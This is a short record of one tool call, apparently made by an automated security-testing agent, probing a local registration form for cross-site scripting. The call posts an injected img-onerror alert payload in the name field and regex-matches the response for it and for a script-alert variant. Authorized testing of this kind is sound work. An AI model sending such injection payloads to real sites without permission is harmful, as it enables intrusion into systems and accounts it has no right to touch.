# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 跟随重定向到step2检查img payload回显","directly_call_identifier":"reg_xss_post_name_img_follow_redirect","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: csrftoken=aqL1h64Wk20xJgU5dWl8M7cVmR0Bhpcg","https":"auto","keyword":"\u003cimg","method":"POST","post-params":"csrfmiddlewaretoken=aqL1h64Wk20xJgU5dWl8M7cVmR0Bhpcg\u0026name=\"\u003e\u003cimg src=x onerror=alert(1)\u003e\u0026password=testpass1234","redirect-times":3,"regexp-match":"\u003cimg src=x onerror=alert\\(1\\)\u003e|\u003cscript\u003ealert\\(document\\.domain\\)\u003c/script\u003e|Content-Security-Policy|X-XSS-Protection","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32790/accounts/register/step1/"},"next_movements":[{"id":"reg_xss_post_name_script_follow_redirect","op":"done"},{"id":"reg_xss_post_name_img","op":"doing"}]}
```

